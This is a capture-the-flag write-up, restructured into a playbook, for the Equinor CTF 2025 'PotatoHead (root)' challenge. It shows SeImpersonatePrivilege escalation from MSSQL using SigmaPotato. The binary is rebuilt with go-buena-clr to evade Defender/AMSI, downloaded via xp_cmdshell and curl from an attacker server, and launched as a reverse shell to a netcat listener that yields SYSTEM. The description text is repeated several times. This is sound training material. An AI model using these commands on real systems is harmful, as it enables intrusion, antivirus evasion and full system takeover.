# PotatoHead (root)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-671D1303AB341097`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/boot2root/PotatoHead (root)/JQ/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/JQ/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

By displaying the privileges, it is revealed that the MSSQL account holds the SeImpersonatePrivilege, which can be leveraged for LPE. Different exploits such as SigmaPotato.exe and JuicyPotato.exe can be used to exploit this privilege to achieve LPE. However, exploitation is being prevented because Defender keeps terminating processes and removing content it identifies as malicious. Therefore, the binary needs to be modified to avoid detection.

## Concept

By displaying the privileges, it is revealed that the MSSQL account holds the SeImpersonatePrivilege, which can be leveraged for LPE. Different exploits such as SigmaPotato.exe and JuicyPotato.exe can be used to exploit this privilege to achieve LPE. However, exploitation is being prevented because Defender keeps terminating processes and removing content it identifies as malicious. Therefore, the binary needs to be modified to avoid detection.

## Objective

Reproduce the documented solution for PotatoHead (root) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Downloading Go-Buena-CLR
- Re-Building the Potato Binary Using Go-Buena-CLR
- Launching a Listener

## Tools

curl, netcat, file, git

## Phases

### enumeration: Enumeration

By displaying the privileges, it is revealed that the MSSQL account holds the SeImpersonatePrivilege, which can be leveraged for LPE. Different exploits such as SigmaPotato.exe and JuicyPotato.exe can be used to exploit this privilege to achieve LPE. However, exploitation is being prevented because Defender keeps terminating processes and removing content it identifies as malicious. Therefore, the binary needs to be modified to avoid detection.

```bash
SQL (sa  dbo@master)> xp_cmdshell whoami /all

SeImpersonatePrivilege        Impersonate a client after authentication Enabled
```

**Expected:** revealed that the MSSQL account holds the SeImpersonatePrivilege, which can be leveraged for LPE.

### analysis: Downloading Go-Buena-CLR

Go-Buena-CLR can enable AMSI evasion in some environments by hosting the CLR from a nonstandard process. The tool can be downloaded using the following command:

```bash
git clone https://github.com/almounah/go-buena-clr.git
```

### analysis: Re-Building the Potato Binary Using Go-Buena-CLR

Next, navigate to the go-buena-clr/examples/BuenaVillage directory and rebuild the exploit binary using the helper.go program, as shown below: Note: Initially, I was able to escalate privileges by utilizing the newest version of the sigmapotato.exe exploit in this challenge, but later it started getting blocked by AV, so I ended up downloading the oldest version of the exploit (version v1.0.0), which successfully ran with the help of the custom CLR without getting removed.

```bash
cd go-buena-clr/examples/BuenaVillage
go get github.com/almounah/go-buena-clr
go run helper/helper.go -file=/path/to/sigmapotato.exe && GOOS=windows GOARCH=amd64 go build -o modified-sigmapotato.exe
file modified-sigmapotato.exe
modified-sigmapotato.exe: PE32+ executable for MS Windows 6.01 (console), x86-64, 15 sections
```

**Expected:** shown below: Note: Initially, I was able to escalate privileges by utilizing the newest version of the sigmapotato.

### analysis: Launching a Listener

Launch a netcat listener on the desired port that the system will connect to.

```bash
rlwrap nc -lvnp 4444
listening on [any] 4444 ...
```

### exploitation: Executing the Reverse Shell Command

Copy the modified-sigmapotato.exe binary to the directory where your web server or SMB server is running, then download it from within the mssql instance. Use modified-sigmapotato.exe to run its reverse shell function to connect to your host.

```bash
SQL (sa  dbo@master)> exec xp_cmdshell 'curl.exe http://{target_ip}:8888/modified-sigmapotato.exe -o C:\users\public\downloads\modified-sigmapotato.exe'
```

### exploitation: Executing the Reverse Shell Command (command 2)

Copy the modified-sigmapotato.exe binary to the directory where your web server or SMB server is running, then download it from within the mssql instance. Use modified-sigmapotato.exe to run its reverse shell function to connect to your host.

```bash
SQL (sa  dbo@master)> exec xp_cmdshell 'C:\users\public\downloads\modified-sigmapotato.exe --revshell {target_ip} 4444'
```

### flag_recovery: Reading the Flag

With system access obtained, the flag is now accessible. Flag: <REDACTED_FLAG>

```bash
rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 58430
whoami
nt authority\system
PS C:\Windows\system32> type c:\users\administrator\flag.txt
<REDACTED_FLAG>
```

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/boot2root/PotatoHead (root)/JQ/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/JQ/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
